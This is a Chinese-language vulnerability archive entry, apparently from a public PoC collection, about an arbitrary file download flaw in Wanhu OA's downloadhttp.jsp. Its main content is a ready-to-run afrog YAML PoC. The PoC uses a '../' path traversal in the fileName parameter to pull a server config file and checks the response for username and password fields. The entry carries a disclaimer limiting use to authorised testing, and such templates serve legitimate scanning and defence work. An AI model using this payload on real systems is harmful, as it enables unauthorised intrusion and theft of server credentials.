---
title: 'wanhu-oa-downloadhttp-file-read: 万户OA downloadhttp.jsp 任意文件下载漏洞'
cve: ''
severity: 高危
type: ''
vendor: 万户
product: wanhu-oa
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-downloadhttp-file-read.yaml
biupoc_url: https://poc.biu.life/ti/xfXG167zb4Nliceg63W6qE2moZzottJr99WmOAxTRjS0fyzdFNPSqszcIhf8FuyaVPHdY1W_IQgj2t8R55SgXKLmHZ2Ty1kxRi506n6okwJN159ZEwgc927hVTh6aqfIN-9nDA
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E4%B8%87%E6%88%B7OA-downloadhttp.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20downloadhttp.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
- https://www.hackjie.com/docs/3345.html
- https://qkl.seebug.org/vuldb/ssvid-90917
- https://www.cnblogs.com/pursue-security/p/17677460.html
- https://buaq.net/go-155255.html
---

# wanhu-oa-downloadhttp-file-read: 万户OA downloadhttp.jsp 任意文件下载漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xfXG167zb4Nliceg63W6qE2moZzottJr99WmOAxTRjS0fyzdFNPSqszcIhf8FuyaVPHdY1W_IQgj2t8R55SgXKLmHZ2Ty1kxRi506n6okwJN159ZEwgc927hVTh6aqfIN-9nDA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：wanhu-oa
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

万户OA downloadhttp.jsp文件存在任意文件下载漏洞，攻击者通过漏洞可以下载服务器上的任意文件app="万户网络-ezOFFICE"

## PoC

```yaml
id: wanhu-oa-downloadhttp-file-read

info:
  name: 万户OA downloadhttp.jsp 任意文件下载漏洞
  author: zan8in
  severity: high
  description: |
    万户OA downloadhttp.jsp文件存在任意文件下载漏洞，攻击者通过漏洞可以下载服务器上的任意文件
    app="万户网络-ezOFFICE"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20downloadhttp.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html

rules: 
  r0:
    request:
      method: GET
      path: /defaultroot/site/templatemanager/downloadhttp.jsp?fileName=../public/edit/jsp/config.jsp
    expression: response.status == 200 && response.body.bcontains(b'<%') && response.body.bcontains(b'//Username') && response.body.bcontains(b'//Password')
expression: r0()
```

独立文件：[`pocs/2025/2025_wanhu-oa-downloadhttp-file-read-万户oa-downloadhttp-jsp-任意文件下载漏洞.yaml`](../../pocs/2025/2025_wanhu-oa-downloadhttp-file-read-万户oa-downloadhttp-jsp-任意文件下载漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-downloadhttp-file-read.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E4%B8%87%E6%88%B7OA-downloadhttp.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20downloadhttp.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
- https://www.hackjie.com/docs/3345.html
- https://qkl.seebug.org/vuldb/ssvid-90917
- https://www.cnblogs.com/pursue-security/p/17677460.html
- https://buaq.net/go-155255.html
